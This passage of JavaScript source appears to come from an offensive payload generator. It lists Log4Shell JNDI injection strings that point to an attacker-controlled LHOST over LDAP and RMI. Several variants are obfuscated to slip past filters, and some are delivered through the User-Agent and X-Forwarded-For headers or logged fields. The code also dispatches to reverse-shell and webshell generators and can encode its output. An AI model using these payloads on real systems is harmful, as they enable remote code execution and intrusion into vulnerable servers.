          { name: "rmi", payload: "${jndi:rmi://LHOST:1099/a}" },
          { name: "lower", payload: "${jndi:ldap://LHOST:1389/a}" },
          { name: "upper", payload: "${JNDI:LDAP://LHOST:1389/a}" },
          { name: "obfuscated_dollar", payload: "${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://LHOST:1389/a}" },
          { name: "obfuscated_env", payload: "${${env:NaN:-j}ndi:${env:NaN:-l}dap://LHOST:1389/a}" },
          { name: "obfuscated_unicode", payload: "${j\\u006edi:ldap://LHOST:1389/a}" },
          { name: "nested_lookup", payload: "${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://LHOST:1389/a}" },
          { name: "via_header", payload: "User-Agent: ${jndi:ldap://LHOST:1389/a}" },
          { name: "via_xff", payload: "X-Forwarded-For: ${jndi:ldap://LHOST:1389/a}" },
          { name: "via_username_field", payload: "${jndi:ldap://LHOST:1389/a} (in any logged string: username, email, search, error)" },
        ];
        break;
      case "reverse_shell": payloads = reverseShells(lhost, lport); break;
      case "webshell": payloads = webshells(); break;
      default: throw new Error(`unknown payload type: ${type}`);
    }
    let encoded;
    if (args.encoding) {
      const kinds = String(args.encoding).split(/[,\s]+/).map((s) => s.trim()).filter(Boolean);
      encoded = [];
      for (const p of payloads) {
        for (const e of encodings(p.payload, ["raw", ...kinds])) {
          encoded.push({ name: p.name, encoding: e.encoding, payload: e.payload });
        }
      }
    }
    return {
      type,
      context: ctx,
      count: payloads.length,
      payloads,
      encoded: encoded ? encoded.slice(0, 300) : undefined,
      notes,
    };
  },
});
